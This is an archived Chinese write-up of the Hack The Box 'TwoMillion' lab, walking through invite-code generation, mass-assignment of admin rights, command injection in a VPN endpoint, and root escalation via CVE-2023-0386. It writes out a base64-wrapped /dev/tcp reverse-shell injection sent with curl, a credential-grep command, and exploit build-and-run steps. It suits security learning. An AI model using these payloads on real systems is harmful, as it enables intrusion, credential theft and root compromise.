---
title: HTB_TwoMillion
author: Dre4m
blog_name: Dre4m
blog_url: https://dre4m017.github.io/
source_url: https://dre4m017.github.io/post/htbtwomillion-zdgxbe.html
published_at: '2025-10-20'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- htb
- 渗透
- web
summary: HTB_TwoMillion信息收集先用nmap扫描哪些端口为开放状态 sudo nmap -sC -sV -p- 10.10.11.221 -oN 10.10.11.221.txt --min-rate 2000​ 在探测中发现了
  2million.htb 域名信息（这里图片没有显示是因为我已经写到/etc/host...
license: 版权归原作者所有
content_hash: sha256:2e9885ee6359278e03fee8e395e1d6d8ff5cb6abbb2086e8919514f7b881d6da
---

> **原文标题**：HTB_TwoMillion
> **作者 / 博客**：Dre4m（[Dre4m](https://dre4m017.github.io/)）
> **原文链接**：<https://dre4m017.github.io/post/htbtwomillion-zdgxbe.html>
> **发布日期**：2025-10-20 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 信息收集

先用nmap扫描哪些端口为开放状态

`sudo nmap -sC -sV -p- 10.10.11.221 -oN 10.10.11.221.txt --min-rate 2000`​

![image](./images/01.webp)

在探测中发现了 2million.htb 域名信息（这里图片没有显示是因为我已经写到`/etc/hosts`​ 里面了

将`10.10.11.221 2million.htb`​ 写到 `/etc/hosts`​ 里面

​`echo "10.10.11.221 2million.htb" | sudo tee -a /etc/hosts`​

## 渗透测试

有两个可以操作的接口，一个是Join，进入/invite，一个是login

/invite

![image](./images/02.webp)

这里注册需要一个邀请码，我们找一下邀请码生成的js文件，它做了混淆，我们可以放到 js 反混淆的解析网站上，解析一下

![image](./images/03.webp)

<https://lelinhtinh.github.io/de4js/>

解析过后代码

![image](./images/04.webp)

verifyInviteCode(code) —— 验证邀请码

makeInviteCode() —— 生成新的邀请码

我们可以直接POST访问`/api/v1/invite/how/to/generate`​生成邀请码

​`curl -X POST http://2million.htb/api/v1/invite/how/to/generate`​

![image](./images/05.webp)

ROT13解码得到`/api/v1/invite/generate`​

​`curl -X POST http://2million.htb/api/v1/invite/generate`​

![image](./images/06.webp)

base64解密一下code

![image](./images/07.webp)

然后正常的注册登录

![image](./images/08.webp)

接下来就是测试，我这里先用dirsearch扫描了一下根目录路由

​`dirsearch -u http://2million.htb`​

![image](./images/09.webp)

这里有两个401问题的路由，也就是路由存在但是未授权

卡住了，看看HTB的官方引导

这里说让点击Connection Pack

![image](./images/10.webp)

bp抓包看一眼

![image](./images/11.webp)

所以这一步骤答案为`/api/v1/user/vpn/generate`​

再次访问/api/v1路由就可成功访问

![image](./images/12.webp)

在最下面看到了最敏感的admin路由

![image](./images/13.webp)

我们按照它规定的传参方式依次传参

​`/api/v1/admin/auth`​

检查不是管理员，返回false

![image](./images/14.webp)

​`/api/v1/admin/vpn/generate`​

返回401

![image](./images/15.webp)

​`/api/v1/admin/settings/update`​

![image](./images/16.webp)

提示content-type不对

![image](./images/17.webp)

缺少参数email

![image](./images/18.webp)

缺少参数is_admin

![image](./images/19.webp)

成功设置为管理员权限

那么刚刚最先开始测试的返回401的接口`/api/v1/admin/vpn/generate`​

再次尝试，返回200

![image](./images/20.webp)

根据提示补全字段后生成VPN证书

![image](./images/21.webp)

那么这个时候就该思考一下这个证书是怎么生成的，有没有可能是执行了一个linux命令生成了VPN证书

我们可以来测试下，先用`;`​结束语句再执行我们想执行的命令

![image](./images/22.webp)

执行成功！

## 获得普通用户权限

‍

kali开启监听

​`nc -lvnp 9001`​

反弹shell

​`echo 'bash -i >& /dev/tcp/10.10.17.13/9001 0>&1' | base64`​

​`curl -X POST http://2million.htb/api/v1/admin/vpn/generate --cookie "PHPSESSID=a3761b60i490hn83mjcqu4rtld" --header "Content-Type: application/json" --data '{"username":"Dre4m;echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNy4xMy85MDAxIDA+JjEK | base64 -d | bash;"}'`​

接收到数据

![image](./images/23.webp)

​`cat /etc/passwd`​

![image](./images/24.webp)

这里可以看到普通用户是admin，我们要想办法拿到这个权限

寻找用户名密码是否硬编码在了某些文件里

​`find . -type f -exec grep -iHn "password" {} +`​

![image](./images/25.webp)

用这个用户名密码进行登录

![image](./images/26.webp)

ssh登录一下

## 提权

​`find / -perm -u=s -type f 2>/dev/null`​

![image](./images/27.webp)

这是一个Ubuntu内核OverlayFS权限逃逸漏洞

所以看一下Ubuntu内核版本`uname -r`​

为5.15.70-051570-generic

![image](./images/28.webp)

找到对应的EXP

<https://github.com/sxlmnwb/CVE-2023-0386>

clone到kali里面

​`scp CVE-2023-0386-master.zip admin@10.10.11.221:/home/admin/CVE-2023-0386-master.zip`​

ssh登录admin用户

```java
cp CVE-2023-0386-master.zip /tmp/
cd /tmp
unzip CVE-2023-0386-master.zip
cd CVE-2023-0386-master/
make all
./fuse ./ovlcap/lower ./gc &
./exp
```

最后`id`​验证一下

![image](./images/29.webp)

拿到最后的flag

![image](./images/30.webp)

---

## 引导模式最后部分

[Alternative Priv Esc] What is the version of the GLIBC library on TwoMillion?

用`ldd --version`​命令查看

![image](./images/31.webp)

[Alternative Priv Esc] What is the CVE ID for the 2023 buffer overflow vulnerability in the GNU C dynamic loader?

2023 年 GNU C Library（glibc）动态链接器 `ld.so`​ 中确实公开过一个缓冲区溢出漏洞，它的官方编号是：

**CVE-2023-4911**

又被称为 “Looney Tunables” 漏洞。

它是一个影响 GLIBC **动态加载器（ld.so）** 的本地提权漏洞，允许本地用户提升到 root。

[Alternative Priv Esc] With a shell as admin or www-data, find a POC for Looney Tunables. What is the name of the environment variable that triggers the buffer overflow? After answering this question, run the POC and get a shell as root.

​`GLIBC_TUNABLES`​

‍
